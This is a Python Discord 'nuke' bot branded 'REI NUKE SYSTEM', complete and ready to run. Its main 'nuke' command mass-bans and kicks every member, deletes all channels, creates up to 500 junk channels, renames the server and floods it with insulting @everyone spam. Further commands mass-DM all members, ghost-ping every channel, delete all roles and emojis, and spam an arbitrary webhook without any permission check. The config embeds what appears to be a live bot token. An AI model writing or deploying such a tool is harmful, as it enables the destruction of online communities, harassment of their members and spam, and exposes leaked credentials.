import discord
from discord.ext import commands
import asyncio
import aiohttp
from datetime import datetime

# ══════════════════════════════════════════════════════════════
#   CONFIG
# ══════════════════════════════════════════════════════════════

BOT_TOKEN           = "MTU4Mzg2NTAyOTMxOTU4OTkyMA.G2Pwiy.7z5hHPh8fiucB4QJhNJ-ZSbHsqk1t5gnmNetLo"
PREFIX              = "x"
CUSTOM_CHANNEL_NAME = "GON-ON-TOP"
CUSTOM_SERVER_NAME  = "// GON SERVER"
CUSTOM_MESSAGE      = "BOBO KA TOL GON ON TOP LANG TANGA @everyone @here "
CUSTOM_ICON_URL     = "https://i.imgur.com/your-image.png"
CHANNEL_COUNT       = 30
MSGS_PER_CHANNEL    = 40
SPAM_DELAY          = 0.05
CHANNEL_CREATE_DELAY = 0.05

# ══════════════════════════════════════════════════════════════
#   YELLOW-WHITE-GOLD GRADIENT ENGINE
# ══════════════════════════════════════════════════════════════

RESET = "\033[0m"
BOLD  = "\033[1m"

GRAD = [
    "\033[38;2;255;215;0m",    # Gold
    "\033[38;2;255;220;30m",
    "\033[38;2;255;225;60m",
    "\033[38;2;255;230;90m",
    "\033[38;2;255;235;120m",
    "\033[38;2;255;240;150m",
    "\033[38;2;255;242;170m",
    "\033[38;2;255;244;190m",
    "\033[38;2;255;246;210m",
    "\033[38;2;255;248;225m",
    "\033[38;2;255;250;240m",
    "\033[38;2;255;252;248m",
    "\033[38;2;255;253;252m",
    "\033[38;2;255;255;255m",  # White
]

def grad(text, reverse=False):
    colors = GRAD[::-1] if reverse else GRAD
    result = ""
    total  = len(text)
    if total == 0:
        return text
    for i, ch in enumerate(text):
        idx    = int((i / max(total - 1, 1)) * (len(colors) - 1))
        result += colors[idx] + ch
    return result + RESET

def log(tag, msg):
    print(
        BOLD + grad("[ " + tag + " ]", reverse=True) + RESET +
        " " + grad(str(msg))
    )

def log_r(tag, msg):
    print(
        BOLD + grad("[ " + tag + " ]") + RESET +
        " " + grad(str(msg), reverse=True)
    )

# ══════════════════════════════════════════════════════════════
#   REI BANNER - YELLOW-WHITE-GOLD
# ══════════════════════════════════════════════════════════════

def print_banner():
    art = [
        "╔══════════════════════════════════════════════════════════════╗",
        "║                                                              ║",
        "║     ██████╗ ███████╗██╗                                          ║",
        "║     ██╔══██╗██╔════╝██║                                          ║",
        "║     ██████╔╝█████╗  ██║                                          ║",
        "║     ██╔══██╗██╔══╝  ██║                                          ║",
        "║     ██║  ██║███████╗███████╗                                    ║",
        "║     ╚═╝  ╚═╝╚══════╝╚══════╝                                    ║",
        "║                                                              ║",
        "╚══════════════════════════════════════════════════════════════╝",
    ]
    print()
    for i, line in enumerate(art):
        print(BOLD + grad(line, reverse=(i % 2 == 1)) + RESET)
    print()
    print(" " * 22 + grad("✦ REI NUKE SYSTEM ✦", reverse=True))
    print(" " * 25 + grad("⚡ PREFIX: " + PREFIX + "  |  SERVER: UNKNOWN ⚡"))
    print(" " * 20 + BOLD + grad("═══════════════════════════════════════════════════════════════") + RESET)
    print()

def print_phase(num, desc):
    bar   = BOLD + grad("  ├─────────────────────────────────────────────┤", reverse=(num % 2 == 0)) + RESET
    label = grad("  │ ") + BOLD + grad("PHASE " + str(num), reverse=True) + RESET + " " + grad("→ " + desc)
    print(bar)
    print(label)

def print_done_box(title, label1, val1, label2="", val2=""):
    top      = BOLD + grad("  ╔══════════════════════════════════════════════╗") + RESET
    bot_line = BOLD + grad("  ╚══════════════════════════════════════════════╝") + RESET
    mid      = BOLD + grad("  ╠══════════════════════════════════════════════╣", reverse=True) + RESET
    print()
    print(top)
    print(grad("  ║") + "  " + BOLD + grad(title + " — 6767", reverse=True) + RESET)
    print(mid)
    print(grad("  │ ") + grad(label1.ljust(9), reverse=True) + " : " + grad(str(val1)))
    if label2:
        print(grad("  │ ") + grad(label2.ljust(9), reverse=True) + " : " + grad(str(val2)))
    print(bot_line)
    print()

# ══════════════════════════════════════════════════════════════
#   BOT SETUP
# ══════════════════════════════════════════════════════════════

intents = discord.Intents.all()
bot = commands.Bot(command_prefix=PREFIX, intents=intents)
bot.remove_command("help")

@bot.event
async def on_ready():
    print_banner()
    
    # Two-column command display with new order and proper spacing
    cmds_left = [
        ("INFO", "Prefix    : " + PREFIX),
        ("",     ""),
        ("CMD",  PREFIX + "ghost    → ghost ping all channels"),
        ("CMD",  PREFIX + "massdm   → dm all members"),
        ("CMD",  PREFIX + "webhook  → bomb a webhook"),
        ("CMD",  PREFIX + "purge    → bulk delete messages"),
        ("CMD",  PREFIX + "ping     → latency"),
        ("CMD",  PREFIX + "info     → server info"),
        ("CMD",  PREFIX + "members  → list all members"),
        ("CMD",  PREFIX + "channels → list all channels"),
        ("CMD",  PREFIX + "status   → bot status"),
    ]
    
    cmds_right = [
        ("",     ""),
        ("",     ""),
        ("CMD",  PREFIX + "nuke     → full nuke all phases"),
        ("CMD",  PREFIX + "spam     → spam all text channels"),
        ("CMD",  PREFIX + "kick     → kick all members"),
        ("CMD",  PREFIX + "ban      → ban all members"),
        ("CMD",  PREFIX + "rename   → rename server"),
        ("CMD",  PREFIX + "icon     → change server icon"),
        ("CMD",  PREFIX + "say      → send a message"),
        ("CMD",  PREFIX + "create   → create channels (exact name)"),
        ("CMD",  PREFIX + "delch    → delete all channels"),
    ]
    
    # Print header
    print()
    print(grad("  ╔══════════════════════════════════════════════════════════════════════════════╗"))
    print(grad("  ║") + " " * 10 + BOLD + grad("COMMANDS LIST", reverse=True) + " " * 73 + grad("║"))
    print(grad("  ╠══════════════════════════════════════════════════════════════════════════════╣"))
    
    # Print commands in two columns
    max_len = max(len(cmd[1]) for cmd in cmds_left if cmd[0] != "")
    for i in range(max(len(cmds_left), len(cmds_right))):
        left_cmd = cmds_left[i] if i < len(cmds_left) else None
        right_cmd = cmds_right[i] if i < len(cmds_right) else None
        
        left_str = ""
        right_str = ""
        
        if left_cmd and left_cmd[0] != "":
            tag, msg = left_cmd
            rev = (i % 2 == 1)
            left_str = BOLD + grad("[ " + tag + " ]", reverse=not rev) + RESET + " " + grad(str(msg), reverse=rev)
            left_str = left_str.ljust(max_len + 15)
        else:
            left_str = " " * (max_len + 15)
        
        if right_cmd and right_cmd[0] != "":
            tag, msg = right_cmd
            rev = (i % 2 == 0)
            right_str = BOLD + grad("[ " + tag + " ]", reverse=not rev) + RESET + " " + grad(str(msg), reverse=rev)
            right_str = right_str.ljust(50)
        else:
            right_str = " " * 50
        
        print(grad("  ║") + " " + left_str + "  ║  " + right_str + grad("║"))
    
    print(grad("  ╚══════════════════════════════════════════════════════════════════════════════╝"))
    print()

# ══════════════════════════════════════════════════════════════
#   CHECK
# ══════════════════════════════════════════════════════════════

async def check(ctx):
    if ctx.guild is None:
        await ctx.send("```[ FAIL ] server only```")
        return False
    bot_member = ctx.guild.get_member(bot.user.id)
    if not bot_member or not bot_member.guild_permissions.administrator:
        await ctx.send("```[ FAIL ] bot needs Administrator```")
        return False
    return True

# ══════════════════════════════════════════════════════════════
#   SHARED
# ══════════════════════════════════════════════════════════════

async def _delete_all_channels(guild):
    print_phase(1, "Deleting all channels")
    results = await asyncio.gather(*[ch.delete(reason="nuke") for ch in guild.channels], return_exceptions=True)
    deleted = sum(1 for r in results if not isinstance(r, Exception))
    log("OK", "Deleted " + str(deleted) + " channels")
    return deleted

async def _create_channels(guild, name, count):
    print_phase(2, "Creating " + str(count) + " channels — " + name)
    results = []
    for i in range(count):
        try:
            ch = await guild.create_text_channel(name=name)
            results.append(ch)
            if (i + 1) % 5 == 0:
                log("CREATE", str(i + 1) + "/" + str(count) + " channels created")
            await asyncio.sleep(CHANNEL_CREATE_DELAY)
        except Exception as e:
            results.append(e)
    created = [r for r in results if not isinstance(r, Exception)]
    log("OK", str(len(created)) + " channels created")
    return created

async def _rename_server(guild, new_name):
    try:
        await guild.edit(name=new_name)
        log("OK", "Server renamed → " + new_name)
        return True
    except Exception as e:
        log("FAIL", "Rename: " + str(e))
        return False

async def _change_icon(guild, icon_url):
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(icon_url, timeout=aiohttp.ClientTimeout(total=10)) as resp:
                if resp.status == 200:
                    await guild.edit(icon=await resp.read())
                    log("OK", "Icon changed")
                    return True
                else:
                    await guild.edit(icon=None)
                    log("FAIL", "Icon URL " + str(resp.status) + " → None")
                    return False
    except Exception as e:
        log("FAIL", "Icon: " + str(e))
        try:
            await guild.edit(icon=None)
        except Exception:
            pass
        return False

async def _kick_all(guild, caller_id):
    print_phase(0, "Kicking all members")
    tasks = [
        m.kick(reason="nuke")
        for m in guild.members
        if not m.bot and m.id != caller_id and m.id != bot.user.id
    ]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    kicked = sum(1 for r in results if not isinstance(r, Exception))
    log("OK", "Kicked " + str(kicked) + " members")
    return kicked

async def _ban_all(guild, caller_id):
    print_phase(0, "Banning all members")
    tasks = [
        guild.ban(m, reason="nuke")
        for m in guild.members
        if not m.bot and m.id != caller_id and m.id != bot.user.id
    ]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    banned = sum(1 for r in results if not isinstance(r, Exception))
    log("OK", "Banned " + str(banned) + " members")
    return banned

async def _spam_channels(channels, message, count):
    total_sent = 0

    async def send_to(channel, msg, n):
        sent = 0
        for _ in range(n):
            try:
                await channel.send(msg)
                sent += 1
                if sent % 10 == 0:
                    log("SENT", "#" + channel.name + " [" + str(sent) + "/" + str(n) + "]")
                await asyncio.sleep(SPAM_DELAY)
            except discord.Forbidden:
                break
            except discord.HTTPException as e:
                if e.status == 429:
                    retry = float(e.response.headers.get("Retry-After", 2))
                    log_r("WAIT", "Rate limit → " + str(retry) + "s")
                    await asyncio.sleep(retry)
                    try:
                        await channel.send(msg)
                        sent += 1
                    except Exception:
                        pass
                else:
                    break
            except Exception:
                break
        return sent

    results = await asyncio.gather(*[send_to(ch, message, count) for ch in channels], return_exceptions=True)
    for r in results:
        if isinstance(r, int):
            total_sent += r
    log("OK", "Total sent: " + str(total_sent))
    return total_sent

# ══════════════════════════════════════════════════════════════
#   COMMANDS
# ══════════════════════════════════════════════════════════════

@bot.command(name="nuke")
@commands.has_permissions(administrator=True)
async def xnuke(ctx,
    channel_name: str = CUSTOM_CHANNEL_NAME,
    server_name:  str = CUSTOM_SERVER_NAME,
    icon_url:     str = CUSTOM_ICON_URL,
    msg:          str = CUSTOM_MESSAGE,
    count:        int = CHANNEL_COUNT
):
    if not await check(ctx):
        return
    count = min(count, 500)
    guild = ctx.guild
    log("NUKE", "Fired by " + str(ctx.author) + " in " + guild.name)
    print_phase(0, "Kick + Ban concurrent")
    await asyncio.gather(_kick_all(guild, ctx.author.id), _ban_all(guild, ctx.author.id), return_exceptions=True)
    await _delete_all_channels(guild)
    created = await _create_channels(guild, channel_name, count)
    print_phase(3, "Rename + Icon concurrent")
    await asyncio.gather(_rename_server(guild, server_name), _change_icon(guild, icon_url), return_exceptions=True)
    print_phase(4, "Spamming messages")
    total_msgs = 0
    if created:
        total_msgs = await _spam_channels(created, msg, MSGS_PER_CHANNEL)
    print_done_box("NUKE COMPLETE", "guild", server_name, "messages", total_msgs)

@bot.command(name="spam")
@commands.has_permissions(administrator=True)
async def xspam(ctx, count: int = 20, *, msg: str = CUSTOM_MESSAGE):
    if not await check(ctx):
        return
    channels = [ch for ch in ctx.guild.channels if isinstance(ch, discord.TextChannel)]
    total = await _spam_channels(channels, msg, count)
    print_done_box("SPAM COMPLETE", "channels", len(channels), "sent", total)

@bot.command(name="kick")
@commands.has_permissions(administrator=True)
async def xkick(ctx):
    if not await check(ctx):
        return
    kicked = await _kick_all(ctx.guild, ctx.author.id)
    print_done_box("KICK COMPLETE", "kicked", kicked)

@bot.command(name="ban")
@commands.has_permissions(administrator=True)
async def xban(ctx):
    if not await check(ctx):
        return
    banned = await _ban_all(ctx.guild, ctx.author.id)
    print_done_box("BAN COMPLETE", "banned", banned)

@bot.command(name="rename")
@commands.has_permissions(administrator=True)
async def xrename(ctx, *, name: str = CUSTOM_SERVER_NAME):
    if not await check(ctx):
        return
    await _rename_server(ctx.guild, name)

@bot.command(name="icon")
@commands.has_permissions(administrator=True)
async def xicon(ctx, url: str = CUSTOM_ICON_URL):
    if not await check(ctx):
        return
    await _change_icon(ctx.guild, url)

@bot.command(name="say")
@commands.has_permissions(administrator=True)
async def xsay(ctx, *, msg: str = CUSTOM_MESSAGE):
    if not await check(ctx):
        return
    try:
        await ctx.send(msg)
        log("SAY", msg[:50])
    except Exception as e:
        log("FAIL", str(e))

@bot.command(name="create")
@commands.has_permissions(administrator=True)
async def xcreate(ctx, name: str = CUSTOM_CHANNEL_NAME, count: int = CHANNEL_COUNT):
    if not await check(ctx):
        return
    count   = min(count, 500)
    created = await _create_channels(ctx.guild, name, count)
    print_done_box("CREATE COMPLETE", "name", name, "created", len(created))

@bot.command(name="delch")
@commands.has_permissions(administrator=True)
async def xdelch(ctx):
    if not await check(ctx):
        return
    deleted = await _delete_all_channels(ctx.guild)
    print_done_box("DELCH COMPLETE", "deleted", deleted)

@bot.command(name="delroles")
@commands.has_permissions(administrator=True)
async def xdelroles(ctx):
    if not await check(ctx):
        return
    results = await asyncio.gather(
        *[r.delete() for r in ctx.guild.roles if r.name != "@everyone"],
        return_exceptions=True
    )
    deleted = sum(1 for r in results if not isinstance(r, Exception))
    print_done_box("DELROLES COMPLETE", "deleted", deleted)

@bot.command(name="emoji")
@commands.has_permissions(administrator=True)
async def xemoji(ctx):
    if not await check(ctx):
        return
    results = await asyncio.gather(*[e.delete() for e in ctx.guild.emojis], return_exceptions=True)
    deleted = sum(1 for r in results if not isinstance(r, Exception))
    print_done_box("EMOJI COMPLETE", "deleted", deleted)

@bot.command(name="ghost")
@commands.has_permissions(administrator=True)
async def xghost(ctx, count: int = 10):
    if not await check(ctx):
        return
    channels = [ch for ch in ctx.guild.channels if isinstance(ch, discord.TextChannel)]

    async def ghost_ch(channel, n):
        for _ in range(n):
            try:
                msg = await channel.send("@everyone")
                await msg.delete()
                await asyncio.sleep(0.1)
            except Exception:
                pass

    await asyncio.gather(*[ghost_ch(ch, count) for ch in channels], return_exceptions=True)
    print_done_box("GHOST COMPLETE", "channels", len(channels), "count", count)

@bot.command(name="massdm")
@commands.has_permissions(administrator=True)
async def xmassdm(ctx, *, msg: str = CUSTOM_MESSAGE):
    if not await check(ctx):
        return
    sent = failed = 0
    for member in ctx.guild.members:
        if member.bot:
            continue
        try:
            await member.send(msg)
            sent += 1
            await asyncio.sleep(0.1)
        except Exception:
            failed += 1
    print_done_box("MASSDM COMPLETE", "sent", sent, "failed", failed)

@bot.command(name="webhook")
async def xwebhook(ctx, webhook_url: str, count: int = 10, *, msg: str = CUSTOM_MESSAGE):
    sent = 0
    async with aiohttp.ClientSession() as session:
        wh = discord.Webhook.from_url(webhook_url, session=session)
        for _ in range(count):
            try:
                await wh.send(msg)
                sent += 1
                await asyncio.sleep(0.05)
            except Exception:
                pass
    print_done_box("WEBHOOK COMPLETE", "sent", sent)

@bot.command(name="purge")
@commands.has_permissions(manage_messages=True)
async def xpurge(ctx, count: int = 100):
    deleted = await ctx.channel.purge(limit=count)
    log("PURGE", "Deleted " + str(len(deleted)) + " messages")

@bot.command(name="ping")
async def xping(ctx):
    lat = round(bot.latency * 1000)
    await ctx.send("```[ PING ] " + str(lat) + "ms — 6767```")
    log("PING", str(lat) + "ms")

@bot.command(name="info")
async def xinfo(ctx):
    if not ctx.guild:
        return
    g = ctx.guild
    await ctx.send(
        "```\n[ SERVER INFO — igc 6767 ]\n"
        "name     : " + g.name + "\n"
        "id       : " + str(g.id) + "\n"
        "owner    : " + str(g.owner) + "\n"
        "members  : " + str(g.member_count) + "\n"
        "channels : " + str(len(g.channels)) + "\n"
        "roles    : " + str(len(g.roles)) + "\n```"
    )
    log("INFO", g.name)

@bot.command(name="members")
async def xmembers(ctx):
    m_list = [f"{m} ({m.id})" for m in ctx.guild.members if not m.bot]
    for chunk in [m_list[i:i+20] for i in range(0, len(m_list), 20)]:
        await ctx.send("```\n" + "\n".join(chunk) + "\n```")

@bot.command(name="channels")
async def xchannels(ctx):
    ch_list = [f"#{ch.name} ({ch.id})" for ch in ctx.guild.channels]
    for chunk in [ch_list[i:i+20] for i in range(0, len(ch_list), 20)]:
        await ctx.send("```\n" + "\n".join(chunk) + "\n```")

@bot.command(name="status")
async def xstatus(ctx):
    await ctx.send(
        "```\n[ STATUS — igc 6767 ]\n"
        "guilds : " + str(len(bot.guilds)) + "\n"
        "users  : " + str(sum(g.member_count for g in bot.guilds)) + "\n"
        "ping   : " + str(round(bot.latency * 1000)) + "ms\n```"
    )

# ══════════════════════════════════════════════════════════════
#   ERROR HANDLER
# ══════════════════════════════════════════════════════════════

@bot.event
async def on_command_error(ctx, error):
    if isinstance(error, commands.MissingPermissions):
        await ctx.send("```[ FAIL ] you need Administrator permission```")
        log("ERR", "Missing perms: " + str(ctx.author))
    elif isinstance(error, commands.BadArgument):
        await ctx.send("```[ FAIL ] bad args```")
    elif isinstance(error, commands.CommandNotFound):
        pass
    else:
        log("ERR", str(error))
        try:
            await ctx.send("```[ FAIL ] " + str(error)[:100] + "```")
        except Exception:
            pass

# ══════════════════════════════════════════════════════════════
#   ENTRY
# ══════════════════════════════════════════════════════════════

async def main():
    async with bot:
        await bot.start(BOT_TOKEN)

if __name__ == "__main__":
    asyncio.run(main())
